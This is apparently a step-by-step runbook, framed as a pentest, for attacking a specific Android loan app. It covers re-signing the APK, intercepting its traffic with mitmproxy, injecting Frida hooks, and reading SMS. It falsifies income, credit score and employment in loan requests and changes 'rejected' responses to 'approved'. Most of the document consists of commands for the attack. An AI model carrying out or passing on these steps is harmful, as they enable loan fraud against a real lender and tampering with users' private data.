## PREREQUISITES
- APK: loan_app.apk (already in ~/loanapp_pentest/apks/)
- Android device/emulator connected
- IP address: 10.115.93.15 (yours may differ)

## PHASE 1: SETUP EMULATOR
### Option A: Use Android Studio GUI
1. Start Android Studio: `/opt/android-studio/bin/studio.sh`
2. Tools → AVD Manager → Create Virtual Device
3. Choose: Pixel 4, Android 13 (API 33), x86_64
4. Download system image if needed
5. Start emulator

### Option B: Use existing device

## PHASE 2: INSTALL APP

# Try original APK
`adb install ~/loanapp_pentest/apks/loan_app.apk`

# If fails with split error, rebuild:
`cd ~/loanapp_pentest
apktool b decompiled/apktool_output -o loan_app_fixed.apk`

# Sign it
`keytool -genkey -v -keystore test.keystore -alias test -keyalg RSA -keysize 2048 -validity 10000 -storepass password -keypass password -dname "CN=Test"
jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 -keystore test.keystore -storepass password loan_app_fixed.apk test`

# Install fixed version
`adb install loan_app_fixed.apk`

## PHASE 3: SETUP INTERCEPTION
### Terminal 1: Start mitmproxy
```
mitmproxy --listen-port 8080
```

### Terminal 2: Configure proxy on Android
On Android device/emulator:
1. Settings → Wi-Fi → Modify network → Advanced → Proxy
2. Manual proxy: 10.115.93.15:8080
3. Save

### Terminal 3: Install certificate
On Android browser:
1. Visit: `http://mitm.it`
2. Download Android certificate
3. Install as "mitmproxy"

## PHASE 4: RUN ATTACK
### Terminal 4: Start Frida
```
frida -U -f com.fincash.kash.loan.bd -l ~/loanapp_pentest/hooks/webview_inject.js
```

### Terminal 5: Start app
```
adb shell am start -n com.fincash.kash.loan.bd/.activity.GianMainActivity
```

## PHASE 5: EXECUTE ATTACK
1. App opens → WebView loads `https://h5.vanshinebd.com/home/loan`
2. **Auto-fill button appears** (top-right corner) - CLICK IT
3. Form auto-fills with: income=50000, creditScore=850
4. Submit loan application
5. Monitor mitmproxy terminal for API calls

## PHASE 6: MODIFY TRAFFIC
In mitmproxy terminal:
- Look for requests to `vanshinebd.com`
- Intercept and modify JSON:
  - Change `monthlyIncome` to 50000
  - Change `creditScore` to 850
  - Change `employmentStatus` to "EMPLOYED"
- If response shows "rejected", change to "approved"

## PHASE 7: HOOK SPECIFIC DATA
If auto-fill doesn't work, run specific hooks:

### Hook SMS reading:
```
frida -U -f com.fincash.kash.loan.bd -l ~/loanapp_pentest/hooks/sms_data_hook.js
```

### Hook loan approval:
```
frida -U -f com.fincash.kash.loan.bd -l ~/loanapp_pentest/hooks/loan_approval_attack.js
```

## PHASE 8: MANUAL MODIFICATION
If automated fails, manually intercept in mitmproxy:
1. Press `i` to set interception
2. Press `Enter` on request to inspect
3. Press `e` to edit
4. Modify JSON values
5. Press `a` to accept changes

## TROUBLESHOOTING
### App won't install:
- Try: `adb install -r -t -g ~/loanapp_pentest/apks/loan_app.apk`
- Or rebuild APK as shown above

### No traffic in mitmproxy:
- Check proxy settings on Android
- Verify certificate installed
- Try: `adb shell settings put global http_proxy 10.115.93.15:8080`

### Frida not working:
- Check device connected: `adb devices`
- Run: `frida-ps -U`

### No auto-fill button:
- JavaScript injection failed
- Try manual form filling with high values

## KEY FILES
- `~/loanapp_pentest/hooks/webview_inject.js` - Main attack script
- `~/loanapp_pentest/hooks/sms_data_hook.js` - SMS data hook
- `~/loanapp_pentest/scripts/RUN_ATTACK.sh` - Full attack script
